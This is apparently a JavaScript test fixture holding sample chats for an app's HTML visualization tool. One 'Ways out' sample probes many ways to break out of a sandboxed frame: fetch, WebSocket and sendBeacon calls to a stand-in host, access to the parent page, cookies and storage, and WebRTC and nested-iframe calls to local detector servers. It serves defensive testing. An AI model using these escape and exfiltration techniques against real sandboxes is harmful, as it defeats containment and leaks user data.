// Sample chats for the visuals flow: three good ones, one that tries every way out, and a task that used the tool.
const samples = require('node:fs').readFileSync(require('node:path').resolve(__dirname, '../fixtures/visuals.md'), 'utf8').replace(/\r/g, '');
const fence = '`'.repeat(3);
const waysOut = `<title>Ways out</title><link rel="preconnect" href="http://127.0.0.1:TCP_PORT"><p>Trying.</p>
<script>
const outside = 'https://outside.invalid/';
const failed = work => Promise.race([Promise.resolve().then(work).then(() => 'allowed', () => 'blocked'), new Promise(done => setTimeout(() => done('blocked'), 1500))]);
const loads = (tag, set) => new Promise(done => { const item = document.createElement(tag); item.onload = () => done('allowed'); item.onerror = () => done('blocked'); set(item); document.body.append(item); setTimeout(() => done('blocked'), 1500); });
/** Opens a call that has to find its own address. Real servers wait on this computer, so a request that gets out is seen. */
const call = () => new Promise((ok, no) => { const peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:UDP_PORT' }, { urls: 'turn:127.0.0.1:TCP_PORT?transport=tcp', username: 'a', credential: 'b' }] }); peer.createDataChannel('x');
  peer.onicecandidate = event => { if (event.candidate) ok(); }; peer.createOffer().then(offer => peer.setLocalDescription(offer)).catch(no); setTimeout(no, 1200); });
window.tried = (async () => ({
  script: await loads('script', item => { item.src = outside + 's.js'; }), fetch: await failed(() => fetch(outside)),
  image: await loads('img', item => { item.src = outside + 'i.png'; }), style: await loads('link', item => { item.rel = 'stylesheet'; item.href = outside + 's.css'; }),
  socket: await failed(() => new Promise((ok, no) => { const s = new WebSocket('wss://outside.invalid/'); s.onopen = ok; s.onerror = no; })),
  font: await failed(() => new FontFace('x', 'url(' + outside + 'f.woff2)').load()), eval: await failed(() => (0, eval)('1')),
  library: await failed(() => { if (typeof Chart === 'undefined') throw 0; }), beacon: navigator.sendBeacon(outside, 'x') && 'blocked',
  parent: await failed(() => parent.document.body), change: await failed(() => { parent.hit = 1; }), app: await failed(() => parent.orbit.data()),
  storage: await failed(() => localStorage.setItem('a', 'b')), cookie: await failed(() => { document.cookie = 'a=b'; if (!document.cookie) throw 0; }),
  popup: await failed(() => { if (!window.open(outside)) throw 0; }), call: await failed(call),
  // A frame's first, blank page runs this before anything could be taken out of it. The servers above would see the call.
  address: await failed(() => new Promise((ok, no) => { const inner = document.createElement('iframe'); inner.src = 'javascript:(' + call + ')().then(() => parent.postMessage("out", "*"), () => 0)';
    addEventListener('message', event => { if (event.data === 'out') ok(); }); document.body.append(inner); setTimeout(no, 1400); })),
  // Opens a connection without a request. Only the server sees it.
  early: await failed(() => { document.body.insertAdjacentHTML('beforeend', '<link rel="preconnect" href="http://127.0.0.1:TCP_PORT">'); throw 0; }),
  nested: await failed(() => new Promise((ok, no) => { const inner = document.createElement('iframe'); inner.srcdoc = '<script>const call = ' + call + ';call().then(() => parent.postMessage("out", "*"), () => 0)<\\/script>';
    addEventListener('message', event => { if (event.data === 'out') ok(); }); document.body.append(inner); setTimeout(no, 1400); })),
}))();
</script>`;
const chat = (title, text, index) => ({ id: 'v' + index, title, updated: 2000 - index, mode: 'chat', steps: [], messages: [
  { id: 'vq' + index, role: 'user', text: 'Show me.' }, { id: 'va' + index, role: 'assistant', status: 'done', text }] });
const call = (id, args) => [{ id: 'm' + id, role: 'assistant', status: 'done', text: '', toolCalls: [{ id, name: 'render_visualization', arguments: JSON.stringify(args) }] }];
const boxes = { title: 'Two boxes', html: '<p id="one">One</p><p>Two</p>', libraries: '' };
/** Starts the two servers a call would reach, and puts their ports into the sample. */
async function listen(threads, stats) {
  const udp = require('node:dgram').createSocket('udp4').on('message', () => stats.network.push('udp'));
  const tcp = require('node:net').createServer(socket => { stats.network.push('tcp'); socket.destroy(); });
  await new Promise(done => udp.bind(0, '127.0.0.1', done));
  await new Promise(done => tcp.listen(0, '127.0.0.1', done));
  for (const message of threads.flatMap(thread => thread.messages)) if (message.text) message.text = message.text.replaceAll('UDP_PORT', udp.address().port).replaceAll('TCP_PORT', tcp.address().port);
}
module.exports = { listen, visualChats: [
  chat('Things to try', samples, 0), chat('Ways out', fence + 'html visual\n' + waysOut + '\n' + fence, 1),
  { id: 'v9', title: 'A task with a visual', updated: 1990, mode: 'act', project: 'Museum', steps: [
    { id: 's1', name: 'render_visualization', callId: 'c1', status: 'failed', params: { problem: 'Send a title of 1 to 80 characters.' }, output: 'Send a title of 1 to 80 characters.' },
    { id: 's2', name: 'render_visualization', callId: 'c2', status: 'approved', params: boxes, output: 'Shown to the owner.' }],
  messages: [{ id: 'vq9', role: 'user', text: 'Show two boxes.' }, ...call('c1', { html: 'x' }), { id: 'r1', role: 'tool', status: 'done', toolId: 'c1', text: 'Send a title of 1 to 80 characters.' },
    ...call('c2', { ...boxes, libraries: [] }), { id: 'r2', role: 'tool', status: 'done', toolId: 'c2', text: 'Shown to the owner.' }] },
] };
